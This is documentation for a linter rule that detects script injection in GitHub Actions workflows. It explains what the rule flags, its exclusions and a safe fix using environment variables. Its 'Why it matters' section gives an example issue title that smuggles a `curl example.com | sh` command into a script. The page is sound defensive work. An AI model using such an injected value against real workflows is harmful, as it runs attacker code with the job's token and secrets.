# workflow-script-injection

Severity: error.

## What it finds

Expressions such as `${{ github.event.issue.title }}` inside a `run` script or the script of `actions/github-script`, in workflows and composite actions, when anyone who opens an issue or a pull request can choose the value.

Workflows that only start by hand or on a schedule are left out, because no stranger writes anything for them. So is `github.head_ref` when no event is about a pull request, because it is [empty](https://docs.github.com/en/actions/reference/workflows-and-actions/contexts#github-context). So is `toJSON(...)` between `<< 'END'` and `END`, where the shell changes nothing.

What the author of a pull request writes is left out when the step, its job or a job that it needs only runs for a bot, as with `if: github.event.pull_request.user.login == 'dependabot[bot]'`. Do not use `github.actor` for this: see [workflow-bot-actor](workflow-bot-actor.md).

It is also left out when that condition needs `github.event.pull_request.head.repo.full_name == github.repository`, because a fork never passes it.

It does not follow a value through step outputs or inputs. [workflow-indirect-injection](workflow-indirect-injection.md) follows it through `env`.

## Why it matters

GitHub puts the text in the script before running it. An issue called `"; curl example.com | sh; "` becomes a command, which runs with the token and the secrets of the job.

## How to fix it

Pass the value in a variable:

```yaml
- run: echo "$TITLE"
  env:
    TITLE: ${{ github.event.issue.title }}
```

In `actions/github-script`, use `context.payload` or `process.env`.

## When to turn it off

Do not. If one place is safe, ignore just that line and say why. [zizmor](https://github.com/zizmorcore/zizmor) looks for this in more places.
